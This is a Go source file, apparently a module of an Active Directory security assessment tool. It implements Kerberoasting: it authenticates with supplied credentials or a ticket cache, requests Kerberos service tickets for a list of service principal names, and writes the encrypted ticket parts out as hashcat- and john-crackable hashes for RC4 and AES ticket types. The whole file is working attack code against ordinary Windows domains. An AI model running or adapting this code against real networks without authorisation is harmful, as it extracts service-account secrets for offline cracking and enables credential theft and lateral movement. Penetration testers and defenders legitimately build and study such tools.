// Package kerberoast actively requests Kerberos service tickets (TGS-REQ) for a list of
// SPNs and extracts the still-service-key-encrypted part as a hashcat/john-crackable hash.
// This is Kerberoasting: no special rights are needed, any authenticated domain account can
// request a service ticket for any other account's SPN, and the KDC happily hands back a
// ticket encrypted with the target service account's own key - crackable offline if that
// account's password is weak. Nothing here ever attempts to decrypt or crack a hash itself.
package kerberoast

import (
	"encoding/hex"
	"fmt"
	"strings"

	"github.com/Adarsh-S-R/KeylineAD/internal/model"
	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/credentials"
)

// Hash is one successfully extracted, still-encrypted service ticket.
type Hash struct {
	SAMAccountName string
	SPN            string
	EType          int32
	Hashcat        string
}

// Failure records one SPN that could not be roasted (e.g. principal unknown, SPN stale).
type Failure struct {
	SPN string
	Err error
}

// Roast requests a service ticket for each SPN using the scan's own credentials and
// extracts the encrypted part. It does not stop on a single SPN's failure.
func Roast(cfg *model.ScanConfig, spns []string) ([]Hash, []Failure) {
	server := cfg.Server
	if server == "" {
		server = cfg.Domain
	}
	kconf, err := config.NewFromString(krb5ConfText(cfg.Domain, server))
	if err != nil {
		return nil, []Failure{{Err: fmt.Errorf("build krb5 config: %w", err)}}
	}

	var cl *client.Client
	switch {
	case cfg.CCachePath != "":
		cc, err := credentials.LoadCCache(cfg.CCachePath)
		if err != nil {
			return nil, []Failure{{Err: fmt.Errorf("load ccache: %w", err)}}
		}
		cl, err = client.NewFromCCache(cc, kconf)
		if err != nil {
			return nil, []Failure{{Err: fmt.Errorf("ccache client: %w", err)}}
		}
	case cfg.NTHash != "":
		return nil, []Failure{{Err: fmt.Errorf("kerberoast needs a password or --ccache: an NT hash alone can't derive the RC4 Kerberos key through this client's API")}}
	case cfg.Password != "":
		cl = client.NewWithPassword(cfg.Username, strings.ToUpper(cfg.Domain), cfg.Password, kconf, client.DisablePAFXFAST(true))
	default:
		return nil, []Failure{{Err: fmt.Errorf("kerberoast needs --password or --ccache")}}
	}
	defer cl.Destroy()

	if err := cl.Login(); err != nil {
		return nil, []Failure{{Err: fmt.Errorf("kerberos AS-REQ failed: %w", err)}}
	}

	var hashes []Hash
	var fails []Failure
	for _, spn := range spns {
		tkt, _, err := cl.GetServiceTicket(spn)
		if err != nil {
			fails = append(fails, Failure{SPN: spn, Err: err})
			continue
		}
		h, err := hashcatFormat(cl.Credentials.UserName(), cl.Credentials.Domain(), spn, tkt.EncPart.EType, tkt.EncPart.Cipher)
		if err != nil {
			fails = append(fails, Failure{SPN: spn, Err: err})
			continue
		}
		hashes = append(hashes, Hash{SAMAccountName: cl.Credentials.UserName(), SPN: spn, EType: tkt.EncPart.EType, Hashcat: h})
	}
	return hashes, fails
}

// hashcatFormat matches hashcat modes 13100 (RC4, etype 23), 19600 (AES128, etype 17) and
// 19700 (AES256, etype 18) for a TGS-REP. For RC4, RFC 4757's wire layout is a 16-byte
// HMAC-MD5 checksum followed by the encrypted data, which is exactly the split hashcat's
// legacy "$krb5tgs$23$*...*$checksum$edata2" format expects. AES tickets carry their own
// trailing integrity tag already appended on the wire, so the full ciphertext is used as-is.
func hashcatFormat(user, realm, spn string, et int32, cipher []byte) (string, error) {
	switch et {
	case 23:
		if len(cipher) < 17 {
			return "", fmt.Errorf("RC4 ciphertext too short (%d bytes)", len(cipher))
		}
		return fmt.Sprintf("$krb5tgs$23$*%s$%s$%s*$%s$%s", user, realm, spn, hex.EncodeToString(cipher[:16]), hex.EncodeToString(cipher[16:])), nil
	case 17:
		return fmt.Sprintf("$krb5tgs$17$%s$%s$%s$%s", user, realm, spn, hex.EncodeToString(cipher)), nil
	case 18:
		return fmt.Sprintf("$krb5tgs$18$%s$%s$%s$%s", user, realm, spn, hex.EncodeToString(cipher)), nil
	default:
		return "", fmt.Errorf("unsupported ticket encryption type %d (expected RC4-HMAC 23, AES128 17, or AES256 18)", et)
	}
}

func krb5ConfText(domain, kdc string) string {
	realm := strings.ToUpper(domain)
	return fmt.Sprintf("[libdefaults]\n  default_realm = %s\n  dns_lookup_kdc = false\n  dns_lookup_realm = false\n  rdns = false\n\n[realms]\n  %s = {\n    kdc = %s\n  }\n\n[domain_realm]\n  .%s = %s\n  %s = %s\n",
		realm, realm, kdc, strings.ToLower(domain), realm, strings.ToLower(domain), realm)
}
